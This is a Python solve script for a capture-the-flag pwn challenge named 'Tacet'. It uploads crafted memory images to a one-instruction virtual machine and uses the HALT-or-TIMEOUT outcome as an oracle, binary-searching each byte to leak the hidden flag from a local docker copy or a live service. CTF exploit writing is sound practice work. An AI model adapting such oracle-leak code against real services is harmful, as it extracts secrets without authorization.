#!/usr/bin/env python3
"""Tacet (Pwn, id=88) — recover the key from the HALT/TIMEOUT oracle.

Machine: one instruction (A, B, C):
    mem[B] -= mem[A]; if (mem[B] <= 0) goto C else pc += 3
4096 signed 64-bit cells; the key ASCII bytes sit at cells 1024, 1025, ...
(one byte per cell, zero-padded).  We upload an image and learn only HALT or
TIMEOUT.

Oracle for one byte K:
    cell0 = A = 8      (guess)
    cell1 = B = 1024+k
    cell2 = C = -1     -> jump out of range == HALT
    cell3 = A = 8
    cell4 = B = 8
    cell5 = C = 3      -> mem[8]-=mem[8] (=0) then jump to 3 forever == TIMEOUT
    cell8 = guess
Then: K - guess <= 0  ->  HALT, else TIMEOUT.
Binary search gives K; K == 0 means the key ended.

Usage:
    python3 solve.py local     # docker reproduction, local FLAG env
    python3 solve.py HOST PORT # live service (inside the team shell: 127.0.0.1 9189)
"""
import os, socket, subprocess, sys

HERE = os.path.dirname(os.path.abspath(__file__))
FILES = os.path.join(HERE, "files")

def image(addr, guess):
    return [8, addr, -1, 8, 8, 3, 0, 0, guess]

class Link:
    def __init__(self, reader, writer, close=None):
        self.reader, self.writer, self.close = reader, writer, close
        self.buf = b""
    def query(self, cells):
        msg = ("IMG %d " % len(cells)) + " ".join(str(x) for x in cells) + "\n"
        self.writer(msg.encode())
        while True:
            while b"\n" not in self.buf:
                d = self.reader()
                if not d:
                    raise EOFError
                self.buf += d
            line, _, self.buf = self.buf.partition(b"\n")
            s = line.decode("latin1").strip()
            if s in ("HALT", "TIMEOUT"):
                return s

def local_link():
    p = subprocess.Popen(
        ["docker", "run", "--rm", "-i", "--platform", "linux/amd64",
         "-e", "FLAG=LISATHON{local_oracle_test_1234567890}",
         "-v", FILES + ":/w:ro", "-w", "/w", "fission-qa-clang18:noble", "/w/tacet"],
        stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)
    def wr(b):
        p.stdin.write(b)
        p.stdin.flush()
    return Link(lambda: os.read(p.stdout.fileno(), 65536), wr, lambda: p.kill())

def remote_link(host, port):
    s = socket.create_connection((host, port), timeout=20)
    return Link(lambda: s.recv(65536), s.sendall, s.close)

def oracle(link, addr, guess):
    # HALT exactly when key[addr] <= guess
    img = image(addr, guess)
    img[1] = addr
    img[8] = guess
    return link.query(img) == "HALT"

def read_byte(link, addr):
    if oracle(link, addr, 0):
        return 0
    lo, hi = 1, 255
    while lo < hi:
        mid = (lo + hi) // 2
        if oracle(link, addr, mid):
            hi = mid
        else:
            lo = mid + 1
    return lo

def main():
    args = sys.argv[1:]
    if args and args[0] != "local":
        link = remote_link(args[0], int(args[1]))
    else:
        link = local_link()
    key = []
    try:
        for k in range(0, 80):
            b = read_byte(link, 1024 + k)
            if b == 0:
                break
            key.append(b)
    finally:
        if link.close: link.close()
    s = bytes(key).decode("latin1")
    print("KEY:", s)
    return 0 if s.startswith("LISATHON{") else 1

if __name__ == "__main__":
    sys.exit(main())
